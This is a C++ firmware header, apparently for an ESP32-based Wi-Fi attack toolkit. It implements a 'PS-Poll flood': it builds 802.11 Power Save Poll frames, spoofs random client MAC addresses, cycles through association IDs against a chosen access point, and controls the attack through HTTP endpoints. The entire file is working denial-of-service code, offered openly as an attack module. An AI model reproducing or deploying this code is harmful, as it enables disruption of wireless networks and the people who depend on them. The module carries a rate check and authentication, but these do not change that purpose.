#pragma once
// ps_poll_flood.h — Power Save Poll (PS-Poll) flood attack.
// Sends rapid PS-Poll frames spoofing client MACs to exhaust AP buffer queues
// and force repeated buffered frame transmissions.
// Prefix: ppf_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool ppf_running = false;
static TaskHandle_t ppf_task = nullptr;
static volatile uint32_t ppf_errors = 0;
static uint8_t ppf_bssid[6];
static uint8_t ppf_ch = 0;
static uint32_t ppf_sent = 0;
static uint16_t ppf_aid_start = 1;
static uint16_t ppf_aid_end = 64;
static bool ppf_rotate_mac = true;

static String ppf_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// PS-Poll: control frame, subtype 1010 (0xa4), 20 bytes
static size_t ppf_build_pspoll(uint8_t *buf, const uint8_t *bssid, const uint8_t *sta,
                               uint16_t aid) {
  uint8_t *p = buf;
  // Frame control: type=01 (control), subtype=1010 (PS-Poll), PM bit set
  *p++ = 0xa4;
  *p++ = 0x11;
  // AID (Association ID) in Duration/ID field, top 2 bits = 11
  uint16_t aid_field = 0xc000 | (aid & 0x3fff);
  *p++ = (uint8_t)(aid_field & 0xff);
  *p++ = (uint8_t)(aid_field >> 8);
  memcpy(p, bssid, 6);
  p += 6;  // BSSID (RA)
  memcpy(p, sta, 6);
  p += 6;  // STA MAC (TA)
  return (size_t)(p - buf);
}

static void ppf_run(void *) {
  uint8_t frame[32];
  uint8_t sta[6];
  ppf_errors = 0;

  uint16_t cur_aid = ppf_aid_start;

  while (ppf_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    if (ppf_rotate_mac) {
      esp_fill_random(sta, 6);
      sta[0] = (sta[0] & 0xfe) | 0x02;  // locally administered unicast
    } else {
      // Use deterministic MAC based on AID for reproducible testing
      sta[0] = 0x02;
      sta[1] = 0x00;
      sta[2] = (uint8_t)(cur_aid >> 8);
      sta[3] = (uint8_t)(cur_aid & 0xff);
      sta[4] = 0xAA;
      sta[5] = 0xBB;
    }

    size_t n = ppf_build_pspoll(frame, ppf_bssid, sta, cur_aid);
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err != ESP_OK)
      err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

    if (err == ESP_OK)
      ppf_sent++;
    else if (++ppf_errors == 1)
      Serial.printf("[ps_poll] TX: %s\n", esp_err_to_name(err));

    cur_aid++;
    if (cur_aid > ppf_aid_end)
      cur_aid = ppf_aid_start;

    vTaskDelay(pdMS_TO_TICKS(2));
  }
  ppf_task = nullptr;
  vTaskDelete(nullptr);
}

static bool ppf_start(const String &q) {
  String bs = ppf_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    ppf_bssid[i] = (uint8_t)_b[i];

  String ch = ppf_get(q, "ch");
  if (ch.length())
    ppf_ch = ch.toInt();

  String aids = ppf_get(q, "aid_start");
  String aide = ppf_get(q, "aid_end");
  if (aids.length())
    ppf_aid_start = (uint16_t)aids.toInt();
  if (aide.length())
    ppf_aid_end = (uint16_t)aide.toInt();
  if (ppf_aid_start < 1)
    ppf_aid_start = 1;
  if (ppf_aid_end > 2007)
    ppf_aid_end = 2007;
  if (ppf_aid_end < ppf_aid_start)
    ppf_aid_end = ppf_aid_start;

  String rot = ppf_get(q, "rotate");
  if (rot.length())
    ppf_rotate_mac = (rot != "0");

  if (ppf_ch)
    esp_wifi_set_channel(ppf_ch, WIFI_SECOND_CHAN_NONE);
  ppf_sent = 0;
  ppf_errors = 0;
  ppf_running = true;
  xTaskCreate(ppf_run, "ps_poll_flood", 4096, nullptr, 5, &ppf_task);
  return true;
}

static void ppf_stop() {
  ppf_running = false;
}

static void ppf_routes() {
  extern WebServer server;
  server.on("/api/ps_poll/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("ps_poll_flood", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/ps_poll/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("ps_poll_flood");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/ps_poll/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(ppf_running ? 1 : 0) + ",\"sent\":" + String(ppf_sent) +
                    ",\"errors\":" + String(ppf_errors) + ",\"aid_range\":[" +
                    String(ppf_aid_start) + "," + String(ppf_aid_end) + "]}");
  });
}
